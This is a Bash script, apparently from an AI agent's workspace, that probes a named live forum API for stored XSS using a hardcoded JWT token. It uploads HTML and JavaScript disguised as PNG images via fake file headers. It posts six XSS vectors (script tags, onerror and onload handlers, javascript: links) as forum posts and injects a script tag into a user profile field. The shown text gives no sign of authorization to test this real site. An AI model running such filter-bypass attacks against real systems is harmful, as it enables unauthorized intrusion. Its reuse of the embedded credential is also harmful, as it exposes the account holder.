#!/bin/bash
# XSS绕过尝试 - 多种方法

set -euo pipefail

API_BASE="https://jhapi.baimaojianghu.com"
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY"

OUTDIR="/root/.openclaw/workspace/memory/xss-bypass-advanced-$(date +%Y%m%d-%H%M%S)"
mkdir -p "$OUTDIR"

echo "=== XSS高级绕过尝试 ==="
echo "输出目录: $OUTDIR"
echo ""

# 方法1: 尝试上传HTML文件伪装成图片
echo "[方法1] HTML文件伪装成PNG..."
cat > "$OUTDIR/xss.html" << 'HTMLEOF'
<html>
<body>
<script>alert('XSS from HTML')</script>
</body>
</html>
HTMLEOF

# 添加PNG文件头
{
  printf '\x89\x50\x4e\x47\x0d\x0a\x1a\x0a'
  cat "$OUTDIR/xss.html"
} > "$OUTDIR/html-as-png.png"

response=$(curl -s -w "\n%{http_code}" "$API_BASE/index.php/index/upload/image" \
  -H "token: $TOKEN" \
  -F "file=@$OUTDIR/html-as-png.png;type=image/png" \
  2>/dev/null || echo "000")

http_code=$(echo "$response" | tail -1)
body=$(echo "$response" | head -n -1)

if echo "$body" | jq -e '.code == 0' >/dev/null 2>&1; then
  html_url=$(echo "$body" | jq -r '.data.url')
  echo "✓ HTML文件上传成功: $html_url"
  echo "$html_url" >> "$OUTDIR/success-urls.txt"
else
  echo "✗ 失败: $(echo "$body" | jq -r '.msg')"
fi
echo ""

# 方法2: 尝试上传JavaScript文件
echo "[方法2] JavaScript文件伪装成PNG..."
cat > "$OUTDIR/xss.js" << 'JSEOF'
alert('XSS from JS');
console.log('Executed');
JSEOF

{
  printf '\x89\x50\x4e\x47\x0d\x0a\x1a\x0a'
  cat "$OUTDIR/xss.js"
} > "$OUTDIR/js-as-png.png"

response=$(curl -s -w "\n%{http_code}" "$API_BASE/index.php/index/upload/image" \
  -H "token: $TOKEN" \
  -F "file=@$OUTDIR/js-as-png.png;type=image/png" \
  2>/dev/null || echo "000")

http_code=$(echo "$response" | tail -1)
body=$(echo "$response" | head -n -1)

if echo "$body" | jq -e '.code == 0' >/dev/null 2>&1; then
  js_url=$(echo "$body" | jq -r '.data.url')
  echo "✓ JS文件上传成功: $js_url"
  echo "$js_url" >> "$OUTDIR/success-urls.txt"
else
  echo "✗ 失败: $(echo "$body" | jq -r '.msg')"
fi
echo ""

# 方法3: 尝试在Markdown中使用不同的语法
echo "[方法3] 测试Markdown XSS向量..."

# 创建包含各种XSS向量的测试帖子
xss_vectors=(
  '<img src=x onerror=alert("XSS")>'
  '<svg onload=alert("XSS")>'
  '<iframe src="javascript:alert(\"XSS\")"></iframe>'
  '[test](javascript:alert("XSS"))'
  '![test](javascript:alert("XSS"))'
  '<script>alert("XSS")</script>'
)

for i in "${!xss_vectors[@]}"; do
  vector="${xss_vectors[$i]}"
  echo "测试向量 $((i+1)): $vector"
  
  response=$(curl -s "$API_BASE/index.php/index/post/create" \
    -H "token: $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{
      \"title\":\"【XSS测试$((i+1))】请勿回复\",
      \"content\":\"$vector\",
      \"type\":\"tech\",
      \"list_section\":\"tech\"
    }")
  
  if echo "$response" | jq -e '.code == 0' >/dev/null 2>&1; then
    post_id=$(echo "$response" | jq -r '.data.id')
    echo "  ✓ 帖子创建成功: ID=$post_id"
    echo "vector$((i+1))|$post_id|$vector" >> "$OUTDIR/xss-vectors.txt"
    
    # 立即删除
    curl -s "$API_BASE/index.php/index/post/delete" \
      -H "token: $TOKEN" \
      -H "Content-Type: application/json" \
      -d "{\"id\":$post_id}" > /dev/null
  else
    echo "  ✗ 失败"
  fi
done
echo ""

# 方法4: 尝试通过用户资料字段注入
echo "[方法4] 测试用户资料XSS..."

# 保存原始资料
original_profile=$(curl -s "$API_BASE/index.php/index/user/profile" \
  -H "token: $TOKEN" | jq -r '.data')

original_intro=$(echo "$original_profile" | jq -r '.introduction')

# 尝试在简介中注入XSS
xss_intro='<script>alert("XSS")</script>'

response=$(curl -s "$API_BASE/index.php/index/user/update" \
  -H "token: $TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"introduction\":\"$xss_intro\"}")

if echo "$response" | jq -e '.code == 0' >/dev/null 2>&1; then
  echo "✓ 简介更新成功"
  
  # 检查是否被过滤
  new_intro=$(curl -s "$API_BASE/index.php/index/user/profile" \
    -H "token: $TOKEN" | jq -r '.data.introduction')
  
  if [[ "$new_intro" == *"<script>"* ]]; then
    echo "🚨 XSS Payload未被过滤！"
  else
    echo "✓ XSS Payload被过滤: $new_intro"
  fi
  
  # 还原
  curl -s "$API_BASE/index.php/index/user/update" \
    -H "token: $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"introduction\":\"$original_intro\"}" > /dev/null
else
  echo "✗ 更新失败"
fi
echo ""

# 方法5: 检查已上传的文件是否可以直接访问
echo "[方法5] 检查文件直接访问..."

if [ -f "$OUTDIR/success-urls.txt" ]; then
  while IFS= read -r url; do
    echo "尝试访问: $url"
    
    # 尝试直接访问
    content=$(curl -s "$url" 2>/dev/null)
    
    if echo "$content" | grep -q "AccessDenied"; then
      echo "  ✗ 访问被拒绝"
    elif echo "$content" | grep -q "<script>\|<html>"; then
      echo "  🚨 文件内容未被过滤！"
      echo "$content" | head -c 500
    else
      echo "  ✓ 文件被重新编码"
    fi
    echo ""
  done < "$OUTDIR/success-urls.txt"
fi

echo "=== 测试完成 ==="
echo ""
echo "详细日志: $OUTDIR/"
